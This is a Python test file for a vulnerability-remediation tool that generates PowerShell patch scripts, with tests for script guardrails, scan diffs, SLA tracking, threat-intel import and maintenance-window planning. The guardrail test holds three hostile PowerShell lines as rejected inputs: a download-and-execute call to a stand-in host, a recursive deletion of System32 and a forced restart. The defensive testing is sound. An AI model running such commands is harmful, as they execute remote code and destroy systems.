"""Comprehensive tests for Mitigace v3.0:
- Phase 0: Authenticode verification, PowerShell guardrails, safe regexes, semicolon CSV
- Phase 1: SQLite campaign persistence across restarts, Scan-to-Scan Diff, SLA breaches
- Phase 2: Offline CISA KEV & EPSS risk scoring, Pareto Top Fixes, offline feed import
- Phase 3: -WhatIf dry-run, pre-flight, rollback snapshot, Invoke-Campaign.ps1, Verify JSON import
- Phase 4 & 5: Maintenance window planner, HA/cluster anti-affinity, CAB/RFC, .ics, Executive SVG report
"""
from __future__ import annotations

import io
import json
import zipfile
from pathlib import Path

import openpyxl
import pytest
from fastapi.testclient import TestClient

from app import main as main_mod
from app.engine import RemediationEngine
from app.main import app
from app.models import VulnerabilityRow
from app.risk_engine import ThreatIntelEngine
from app.storage import CampaignStore


@pytest.fixture()
def isolated_v3(tmp_path: Path, monkeypatch):
    """Isolate custom rules, SQLite database, and custom KEV/EPSS intel per test."""
    test_engine = RemediationEngine(custom_path=tmp_path / "custom_rules.json")
    test_store = CampaignStore(db_path=tmp_path / "mitigace_test.db")
    test_intel = ThreatIntelEngine(custom_path=tmp_path / "custom_intel.json")

    monkeypatch.setattr(main_mod, "engine", test_engine)
    monkeypatch.setattr(main_mod, "store", test_store)
    monkeypatch.setattr(main_mod, "intel", test_intel)
    main_mod.JOBS.clear()
    return TestClient(app), test_engine, test_store, test_intel, tmp_path


def _make_xlsx(rows):
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Scan"
    ws.append(["Hostname", "Plugin name", "Plugin Output", "Severity", "CVE", "Company", "Operating system"])
    for r in rows:
        ws.append(list(r))
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def test_phase0_authenticode_guardrails_and_regex_safety(isolated_v3):
    client, test_engine, _, _, tmp_path = isolated_v3

    # 1. Authenticode + SHA-256 injected on signed vendor rule (Chrome) & binary check on unsigned (7-Zip)
    rows = [
        VulnerabilityRow(2, "SRV-01", "Google Chrome < 131", r"C:\Program Files\Google\Chrome\Application\chrome.exe", "Critical", "CVE-2024-11111"),
        VulnerabilityRow(3, "SRV-01", "7-Zip < 24.09", r"C:\Program Files\7-Zip\7z.exe", "High", "CVE-2024-11477"),
    ]
    results, summaries = test_engine.analyze_all(rows)
    chrome_res = next(r for r in results if r.rule_id == "chrome")
    seven_res = next(r for r in results if r.rule_id == "7zip")
    assert "Get-AuthenticodeSignature" in chrome_res.script
    assert "Google LLC" in chrome_res.script
    assert "Get-FileHash" in chrome_res.script
    assert "Get-FileHash" in seven_res.script
    assert "MITIGACE_PINNED_SHA256" in seven_res.script

    # Per-server script includes -WhatIf, -VerifyOnly, Test-PendingReboot, Rollback & Verify JSON
    combined = summaries[0].combined_script
    assert "[switch]$WhatIf" in combined
    assert "[switch]$VerifyOnly" in combined
    assert "Test-PendingReboot" in combined
    assert "_rollback.json" in combined
    assert "_verify.json" in combined

    # 2. PowerShell Guardrails block dangerous scripts via API
    bad_scripts = [
        "Write-Host 'Patching'; Restart-Computer -Force",
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://evil.test/p.ps1')",
        "Remove-Item -Path C:\\Windows\\System32 -Recurse -Force",
    ]
    for bad in bad_scripts:
        res = client.post(
            "/api/rules",
            json={
                "id": "bad_rule",
                "name": "Bad Rule",
                "match_keywords": ["badapp"],
                "script_template": bad,
            },
        )
        assert res.status_code == 400
        assert "guardrail" in res.json()["detail"].lower()

    # 3. Invalid regex rejected on save, and broken regex on disk never crashes analysis
    bad_rx = client.post(
        "/api/rules",
        json={
            "id": "broken_rx",
            "name": "Broken Regex",
            "match_keywords": ["C++ (x64"],
            "script_template": "Write-Host 'Safe'",
        },
    )
    assert bad_rx.status_code == 400

    # Corrupt custom_rules.json directly on disk and verify engine still analyzes safely
    (tmp_path / "custom_rules.json").write_text(
        json.dumps([
            {
                "id": "corrupt_disk_rule",
                "name": "Corrupt Disk Rule",
                "category": "Test",
                "priority": 90,
                "match_keywords": ["[unclosed_group("],
                "path_keywords": [],
                "restart_type": "NONE",
                "description": "Fallback literal match",
                "script_template": "Write-Host 'OK'",
            }
        ]),
        encoding="utf-8",
    )
    test_engine.reload_rules()
    res_safe, _ = test_engine.analyze_all(rows)
    assert len(res_safe) == 2

    # 4. Semicolon CSV parsing works cleanly
    csv_bytes = (
        "Hostname;Problem;File Path;Severity;CVE\n"
        "SRV-CSV-01;Mozilla Firefox < 133;C:\\Program Files\\Mozilla Firefox\\firefox.exe;High;CVE-2024-9680\n"
    ).encode("utf-8")
    ins = client.post("/api/inspect", files={"file": ("scan.csv", csv_bytes, "text/csv")})
    assert ins.status_code == 200
    assert ins.json()["row_count"] == 1


def test_phase1_and_2_sqlite_persistence_diff_sla_and_pareto_intel(isolated_v3):
    client, _, _, _, _ = isolated_v3

    # Scan 1 (40 days ago): Chrome (KEV), SMBv1 (KEV + Ransomware), Firefox (KEV)
    scan1_xlsx = _make_xlsx([
        ("SRV-WEB-01", "Google Chrome < 131", r"C:\Program Files\Google\Chrome\Application\chrome.exe", "Critical", "CVE-2024-11111", "Fjordkraft AS", "Windows Server 2022"),
        ("SRV-DB-01", "SMBv1 Protocol Enabled", "", "Critical", "CVE-2017-0144", "Fjordkraft AS", "Windows Server 2019"),
        ("SRV-APP-01", "Mozilla Firefox < 132", r"C:\Program Files\Mozilla Firefox\firefox.exe", "High", "CVE-2024-9680", "Fjordkraft AS", "Windows Server 2022"),
    ])
    ins1 = client.post("/api/inspect", files={"file": ("scan1.xlsx", scan1_xlsx, "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")}).json()
    job1 = ins1["job_id"]

    an1 = client.post(
        "/api/analyze",
        json={
            "job_id": job1,
            "hostname": "Hostname",
            "problem": "Plugin name",
            "file_path": "Plugin Output",
            "severity": "Severity",
            "cve": "CVE",
            "scanned_at": "2026-11-01T08:00:00+00:00",
        },
    )
    assert an1.status_code == 200
    d1 = an1.json()
    camp_id = d1["campaign"]["id"]
    assert d1["campaign"]["customer"] == "Fjordkraft AS"
    assert d1["risk"]["kev_findings_count"] == 3
    assert len(d1["risk"]["pareto_top_fixes"]) == 3
    assert d1["risk"]["pareto_top_fixes"][-1]["cumulative_pct"] == 100.0

    # Persist progress + excluded_rules, then wipe in-memory JOBS to simulate server restart!
    client.post(
        f"/api/progress/{job1}",
        json={
            "progress": {"SRV-WEB-01": {"status": "Hotovo", "note": "Patched", "doneActions": {"0": True}}},
            "excluded_rules": ["firefox"],
        },
    )
    main_mod.JOBS.clear()

    # Rehydrate Scan 1 from SQLite!
    reloaded = client.post(f"/api/scans/{job1}/load")
    assert reloaded.status_code == 200
    rd = reloaded.json()
    assert rd["saved_progress"]["SRV-WEB-01"]["status"] == "Hotovo"
    assert "firefox" in rd["saved_excluded_rules"]

    # Scan 2 (45 days later): Firefox is FIXED, Chrome & SMBv1 PERSIST (breaching 15-day Critical SLA!), PuTTY is NEW
    scan2_xlsx = _make_xlsx([
        ("SRV-WEB-01", "Google Chrome < 131", r"C:\Program Files\Google\Chrome\Application\chrome.exe", "Critical", "CVE-2024-11111", "Fjordkraft AS", "Windows Server 2022"),
        ("SRV-DB-01", "SMBv1 Protocol Enabled", "", "Critical", "CVE-2017-0144", "Fjordkraft AS", "Windows Server 2019"),
        ("SRV-JUMP-01", "PuTTY < 0.81 Nonce Bias", r"C:\Program Files\PuTTY\putty.exe", "High", "CVE-2024-31497", "Fjordkraft AS", "Windows Server 2022"),
    ])
    ins2 = client.post("/api/inspect", files={"file": ("scan2.xlsx", scan2_xlsx, "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")}).json()
    job2 = ins2["job_id"]
    an2 = client.post(
        "/api/analyze",
        json={
            "job_id": job2,
            "campaign_id": camp_id,
            "hostname": "Hostname",
            "problem": "Plugin name",
            "file_path": "Plugin Output",
            "severity": "Severity",
            "cve": "CVE",
            "scanned_at": "2026-12-16T08:00:00+00:00",
        },
    )
    assert an2.status_code == 200
    d2 = an2.json()
    assert d2["diff"]["has_baseline"] is True
    assert d2["diff"]["counts"] == {
        "fixed": 1,
        "new": 1,
        "persisting": 2,
        "reopened": 0,
        "net_change": 0,
    }
    # Chrome & SMBv1 are 45 days old > 15-day Critical SLA -> 2 SLA breaches!
    assert d2["diff"]["sla"]["breached_count"] == 2

    # Offline Threat Intel import (CISA KEV JSON + EPSS CSV)
    kev_feed = json.dumps({
        "vulnerabilities": [
            {"cveID": "CVE-2024-31497", "vulnerabilityName": "PuTTY ECDSA Key Recovery", "knownRansomwareCampaignUse": "Unknown"}
        ]
    }).encode("utf-8")
    imp_kev = client.post("/api/intel/import", files={"file": ("kev.json", kev_feed, "application/json")})
    assert imp_kev.status_code == 200
    assert imp_kev.json()["imported"] == 1

    epss_csv = b"#model_version:v2026.12.01\ncve,epss,percentile\nCVE-2024-31497,0.94100,0.99100\n"
    imp_epss = client.post("/api/intel/import", files={"file": ("epss.csv", epss_csv, "text/csv")})
    assert imp_epss.status_code == 200
    assert imp_epss.json()["imported"] == 1


def test_phase3_4_5_orchestrator_verify_loop_planner_cab_ics_and_exec_report(isolated_v3):
    client, _, _, _, _ = isolated_v3

    xlsx = _make_xlsx([
        ("SQL-NODE-01", "Microsoft SQL Server 2019 Update", r"C:\Program Files\Microsoft SQL Server\MSSQL15", "Critical", "CVE-2024-43451", "Contoso Ltd", "Windows Server 2022"),
        ("SQL-NODE-02", "Microsoft SQL Server 2019 Update", r"C:\Program Files\Microsoft SQL Server\MSSQL15", "Critical", "CVE-2024-43451", "Contoso Ltd", "Windows Server 2022"),
        ("WEB-NODE-01", "Google Chrome < 131", r"C:\Program Files\Google\Chrome\Application\chrome.exe", "High", "CVE-2024-11110", "Contoso Ltd", "Windows Server 2022"),
    ])
    job_id = client.post("/api/inspect", files={"file": ("contoso.xlsx", xlsx, "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")}).json()["job_id"]
    an = client.post(
        "/api/analyze",
        json={
            "job_id": job_id,
            "hostname": "Hostname",
            "problem": "Plugin name",
            "file_path": "Plugin Output",
            "severity": "Severity",
            "cve": "CVE",
        },
    ).json()
    camp_id = an["campaign"]["id"]

    # 1. ZIP & Orchestrator endpoint include Invoke-Campaign.ps1
    orch_res = client.get(f"/api/export/orchestrator/{job_id}")
    assert orch_res.status_code == 200
    assert "Invoke-Command" in orch_res.content.decode("utf-8-sig")

    zip_res = client.get(f"/api/export/scripts/{job_id}")
    with zipfile.ZipFile(io.BytesIO(zip_res.content), "r") as zf:
        assert "Invoke-Campaign.ps1" in zf.namelist()

    # 2. Closed-loop Verify JSON upload flips server statuses automatically
    verify_payload = json.dumps({
        "generated_at": "2026-12-18T15:00:00Z",
        "results": [
            {"hostname": "WEB-NODE-01", "rule_id": "chrome", "status": "SUCCESS", "details": "Chrome updated", "reboot_pending": False},
            {"hostname": "SQL-NODE-01", "rule_id": "sql_server", "status": "SUCCESS", "details": "CU installed", "reboot_pending": True},
        ],
    }).encode("utf-8-sig")
    v_res = client.post(
        f"/api/verify/{job_id}",
        files={"file": ("campaign_verify_results.json", verify_payload, "application/json")},
    )
    assert v_res.status_code == 200
    prog = v_res.json()["progress"]
    assert prog["WEB-NODE-01"]["status"] == "Hotovo"
    assert prog["SQL-NODE-01"]["status"] == "Čeká na servisní okno"

    # 3. HA/Cluster Anti-affinity check + Maintenance Window + CAB + .ics
    client.post("/api/server-groups", json={"campaign_id": camp_id, "hostname": "SQL-NODE-01", "cluster_group": "SQL-CLU-A", "environment": "PROD", "owner": "DBA"})
    client.post("/api/server-groups", json={"campaign_id": camp_id, "hostname": "SQL-NODE-02", "cluster_group": "SQL-CLU-A", "environment": "PROD", "owner": "DBA"})

    mw_res = client.post(
        "/api/windows",
        json={
            "campaign_id": camp_id,
            "title": "Saturday DB Patching",
            "environment": "PROD",
            "start_at": "2026-12-20T22:00:00Z",
            "end_at": "2026-12-21T02:00:00Z",
            "servers": ["SQL-NODE-01", "SQL-NODE-02"],
            "owner": "Patrik",
            "approver": "CAB",
        },
    )
    assert mw_res.status_code == 200
    win = mw_res.json()["window"]
    assert len(win["conflicts"]) == 1
    assert "SQL-CLU-A" in win["conflicts"][0]

    ics_res = client.get(f"/api/windows/{win['id']}/ics?campaign_id={camp_id}")
    assert ics_res.status_code == 200
    assert "BEGIN:VCALENDAR" in ics_res.text
    assert "Saturday DB Patching" in ics_res.text

    cab_res = client.get(f"/api/windows/{win['id']}/cab?campaign_id={camp_id}&job_id={job_id}&lang=en")
    assert cab_res.status_code == 200
    assert "Change Request (CAB / RFC)" in cab_res.text
    assert "SQL-CLU-A" in cab_res.text
    assert "_rollback.json" in cab_res.text

    # 4. Executive HTML/PDF Report with pure-Python inline SVG charts
    exec_res = client.get(f"/api/export/executive/{job_id}?lang=en")
    assert exec_res.status_code == 200
    assert "<svg" in exec_res.text
    assert "Contoso Ltd" in exec_res.text
    assert "Pareto" in exec_res.text
